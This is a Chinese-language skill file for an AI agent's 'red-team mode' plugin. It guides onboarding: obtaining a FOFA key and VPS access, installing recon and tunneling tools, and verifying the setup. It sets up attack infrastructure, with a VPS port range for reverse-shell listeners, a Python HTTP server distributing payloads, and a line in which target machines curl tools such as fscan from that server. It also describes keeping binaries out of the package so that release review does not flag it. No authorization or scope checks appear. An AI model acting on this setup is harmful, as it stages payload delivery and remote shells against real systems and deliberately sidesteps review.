---
name: redteam-setup
description: 首次使用引导：引导提供 FOFA_KEY 与 VPS 登录方式、验证通道可用、给出降级口径（工具链由工具箱附件按需获取） 何时使用：用户第一次使用红队模式时；或 redteam_preflight 报出 onboarding.incomplete / 有技能 broken 时；或用户说"环境没配好""工具装一下"
metadata:
  role: plan
---

> **落库工具**：所有 `redteam_*` 操作经 MCP server 的 `redteam_call` 工具调用，例：
> `redteam_call({ name: "redteam_asset_add", args: { ... } })`。操作名与参数用 `redteam_schema` 查（不带 name 列出全部，带 name 返回 inputSchema）。
> 开工先调 `redteam_call({ name: "redteam_engagement_open", args: { target: "..." } })` 开一个靶标，之后每个操作都在 `args.engagement` 传靶标名或 id。

# 首次使用引导（把环境一次配齐）

**触发条件**（满足任一即执行本技能，不要跳过）：
- `redteam_preflight` 返回里 `onboarding.complete=false`；
- preflight 有 `broken` 技能且原因是"缺环境变量"或"VPS 还是占位符"；
- 用户第一次进红队模式、或明确说"环境/工具没配好"。

**核心原则**：**一次性把话说完，一次要齐**。不要挤牙膏式反复找用户要东西——那是这套引导存在的唯一理由。

## 一、先确认你有没有"工具箱"（本插件不随包分发二进制）

本插件分发技能与安装脚本，但**不随包分发任何渗透二进制**（隧道 / 凭据 /
WebShell / 反弹 Shell / 横向移动 / 未授权利用所需的工具都要自行获取）。原因：包发布审查会把
"安装后自动下载渗透二进制"判定为恶意行为特征，整包会被 Blocked。

- **核心侦察工具（subfinder / httpx / naabu / nuclei / ffuf）**：macOS 上用 Homebrew 装最省事——
  `brew install subfinder httpx naabu nuclei ffuf`，然后建好 preflight 期望的路径：
  `mkdir -p ~/.claude/purge-cc/redteam/toolkit/{subfinder,httpx,naabu,nuclei,ffuf}`，
  每个目录下把二进制软链进去（`ln -sf "$(brew --prefix)/bin/<工具>" ~/.claude/purge-cc/redteam/toolkit/<工具>/<工具>`）。
  nuclei 模板用 `git clone --depth 1 https://github.com/projectdiscovery/nuclei-templates.git ~/.local/nuclei-templates`。
  **注意**：`brew` 的 httpx 是 ProjectDiscovery 那个，别和 `/opt/anaconda3/bin/httpx`（Python 库 CLI）混了——
  本插件用 toolkit 里的绝对路径，不会撞 PATH，但手工敲命令时要写全路径。
- **完整工具箱**：上游 `dsh-redteam-mode-<版本>-toolkit.tar.gz` **只有 README、技能 md 和 `redteam-setup.sh`，不含二进制**。
  它的 `setup.sh --yes` 才是下载二进制的脚本；没有这个脚本就只能自己装。不要误以为解开 tar.gz 工具就齐了。
- **隧道/利用类工具**（suo5 / frp / chisel / fscan / gogo / ligolo）没有 brew 公式，要从各自官方 Release 自行取；
  这类工具还要 VPS 才能发挥，不是装完就能用。
- **都不装**也行：只用侦察/检测向技能（`fofa-recon` / `active-scan` /
  `nuclei-scan` / `web-fingerprint` / `dir-bruteforce` 等）也能开工，只是拿不到需要落地的成果；
  攻击链技能虽随包分发，但依赖的二进制同上，仍需自行获取。

> **红线**：本插件**不替用户下载或安装任何安全工具**。需要什么，说清获取位置，由用户自己取、自己执行。

## 二、要用户提供什么（一次列清，说清"为什么"和"给到哪"）

| 要什么 | 为什么必须 | 给到哪 | 没有会怎样 |
| --- | --- | --- | --- |
| **FOFA_KEY** | 资产测绘（`fofa-recon`）靠它铺开单位互联网资产面；没有就只能靠 crt.sh + 子域枚举，**边缘资产与未备案资产会大量漏掉** | 环境变量 `FOFA_KEY`，或写进 `~/.claude/purge-cc/redteam/.env`（脚本会代写） | 测绘能力降级：找不全资产 → 后面四个阶段都受影响 |
| **VPS 登录方式**（`user@ip` + 私钥路径） | 反弹 Shell 必须落到**公网可控主机**上；载荷投递、隧道中转也依赖它 | `REDTEAM_VPS_HOST`（`用户@主机`）/ `REDTEAM_VPS_KEY`（私钥路径，默认 `~/.claude/purge-cc/redteam/toolkit/vps/id_rsa`） | 拿不到服务器权限、投递不了载荷、进不了内网 |
| （可选）测绘平台 key | Quake / Hunter / ZoomEye 与 FOFA 结果差异大，交叉能多找出资产 | 环境变量，按需 | 少一路交叉验证 |
| （可选）允许 apt 安装 | 补系统工具 | 用户自己执行 `sudo apt install …` | 相关技能降级 |

**话术要求**：列完后**等用户补齐**。不要用"我先用降级方案开工"糊过去——除非用户明确说"就按现有条件打"。

**注意**：用户的 key **不要写进仓库、不要贴进报告、不要在 `redteam_chain_add` 的 `tool` 字段里出现**。
写进 `~/.claude/purge-cc/redteam/.env`（脚本已 `chmod 600`）即可。

### FOFA_KEY 怎么拿（要能指导用户）
1. 登录 <https://fofa.info> → 右上角头像 → **个人中心 → API Key**；
2. 个人版限额：10,000 次查询/月、1 秒 1 次并发（**脚本与技能都按 1 秒 1 次限速，不要调高**，超了会触发 45012 封禁）；
3. 拿到后可以自测：`curl -s "https://fofa.info/api/v1/info/my?key=<KEY>"` —— 返回 `"error":false` 即有效。

### VPS 怎么准备（要能指导用户）
- 一台**公网可达**的 Linux VPS（1 核 1G 够用），安全组放行：`22`（SSH）、`9000-9999`（反弹 Shell 监听段）、`9100`（载荷分发）；
- 生成/放置 SSH 私钥到 `~/.claude/purge-cc/redteam/toolkit/vps/id_rsa`，权限必须 `chmod 600`；
- 确认连通：`ssh -i <私钥> <user>@<ip> 'echo ok'`；
- **载荷分发服务**：VPS 上 `~/payload` 目录 + `python3 -m http.server 9100`（tmux 常驻），
  目标机可 `curl http://<ip>:9100/fscan` 直接拉工具。

## 三、配置完的验证（必须做完才算引导成功）

逐项实测，**不要只看"文件存在"**：

```bash
# 1) FOFA key 有效
curl -s "https://fofa.info/api/v1/info/my?key=$FOFA_KEY" | grep -o '"error":[a-z]*'

# 2) VPS 可达（载荷服务是否在跑由工具箱的体检脚本负责）
ssh -i ~/.claude/purge-cc/redteam/toolkit/vps/id_rsa -o BatchMode=yes <user>@<ip> 'echo ok'

# 3) 技能注册表可见
#    用 redteam_preflight 复核，看 available 列表里实际有哪些技能
```

> 工具二进制与 nuclei 模板库的体检由工具箱里的 `redteam-setup.sh --check` 负责
> （本插件不含该脚本，见第一节）。
## 四、最后一步：写完成标记并复核

配置补齐后，写完成标记（有工具箱脚本时脚本 `--yes` 会自动写；没有就手动写）：

```bash
mkdir -p "$HOME/.claude/purge-cc/redteam" && date -Is > "$HOME/.claude/purge-cc/redteam/.setup-complete"
```

然后**再跑一次 `redteam_preflight`**，确认：`onboarding.complete=true`、`broken` 为空或只剩用户明确接受降级的项。
把最终结论按"能用什么 / 缺什么 / 缺的影响是什么"三条报给用户。

各技能在每次执行时直接从 `~/.claude/purge-cc/redteam/.env` 读取变量，改完对后续命令立即生效，无需重启；
但**已经在跑的长驻进程**（隧道、监听器）仍沿用启动时的值，这类需要重启对应进程。

## 五、用户就是不给某些资源时（降级口径）

| 缺什么 | 降级方案 | 必须向用户说明的限制 |
| --- | --- | --- |
| FOFA_KEY | crt.sh 证书透明 + `passive-recon` + `recon-pipeline`（subfinder/ksubdomain/dnsx）+ 搜索引擎与备案信息 | **资产收集不完整**，未备案/边缘资产会漏；得分上限受影响 |
| VPS | 只做不需要落地的成果（账号权限、数据、未授权访问、WebShell 交付） | **拿不到服务器权限、进不了内网**，`boundary`/`internal`/`central-system` 类得分点基本放弃 |
| 系统工具（nuclei 等） | 用工具箱里的替代品（httpx/subfinder 仍在） | 漏洞发现能力大幅下降，Nday 检测基本瘫痪 |
| 全部都没有 | 只做纯被动信息收集与资产梳理 | 明确告诉用户"这次只能做到信息收集阶段" |

**降级决定要写进汇报**：用户需要知道这次是在什么条件下打的。
